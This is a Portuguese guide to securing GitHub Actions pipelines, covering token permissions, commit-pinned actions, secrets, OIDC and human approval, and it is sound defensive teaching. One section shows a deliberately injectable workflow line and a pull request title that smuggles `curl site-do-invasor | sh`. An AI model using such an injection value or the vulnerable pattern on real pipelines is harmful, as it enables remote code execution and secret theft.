A pipeline lê o seu código, conhece os seus segredos e publica em produção. Quem controla a pipeline controla tudo. Trate-a como um sistema de produção.

## Permissão mínima

O GitHub entrega a cada execução um token para mexer no repositório. Declare só o que precisa, no topo do arquivo:

```yaml
permissions:
  contents: read
```

E amplie apenas no job que exige:

```yaml
jobs:
  imagem:
    permissions:
      contents: read
      packages: write
```

## Fixe o que vem de fora

`uses: alguem/acao@v3` executa o código de outra pessoa com acesso aos seus segredos. A etiqueta `v3` pode ser movida para outro conteúdo a qualquer momento, e isso já foi usado em ataques reais. Para ações de terceiros, fixe pelo commit completo:

```yaml
- uses: alguem/acao@8f4b7f84864484a7bf31766abe9204da3cbe65b3 # v3.2.1
```

O comentário informa a versão para as pessoas, e ferramentas como o Dependabot atualizam os dois juntos.

## Cuidado com texto de fora

O título de um pull request é escrito por qualquer pessoa. Colado em um script, vira comando:

```yaml
- run: echo "Título: ${{ github.event.pull_request.title }}"   # perigoso
```

Um título como `"; curl site-do-invasor | sh; "` seria executado. Passe por variável de ambiente, que é tratada como dado:

```yaml
- run: echo "Título: $TITULO"
  env:
    TITULO: ${{ github.event.pull_request.title }}
```

## Segredos

- Guarde nos segredos da plataforma, e nunca no arquivo.
- Separe por ambiente. A chave de produção só deve existir no job que publica em produção.
- O mascaramento no log é uma rede de proteção, não uma garantia. Basta transformar o texto, em Base64 por exemplo, para ele escapar.
- Pull requests vindos de *forks* não recebem segredos, e isso é bom. Desconfie de receitas que usam `pull_request_target` para contornar.

## Sem segredo é melhor

Com OIDC, a pipeline prova quem é, e o provedor de nuvem devolve uma credencial que vale minutos:

```yaml
permissions:
  id-token: write
  contents: read
```

Do lado da nuvem, a regra precisa conferir **qual repositório e qual branch** estão pedindo. Se aceitar qualquer repositório da organização, um projeto de teste consegue publicar em produção.

## Aprovação humana onde importa

Os *environments* do GitHub permitem exigir que alguém aprove antes de o job rodar, e só liberam os segredos daquele ambiente depois disso. É um bom freio para produção.

## Lista de conferência

1. `permissions` declarado e mínimo?
2. Ações de terceiros fixadas por commit?
3. Texto de usuários só por variável de ambiente?
4. Limite de tempo em todos os jobs?
5. A main só aceita mudança com a pipeline aprovada?
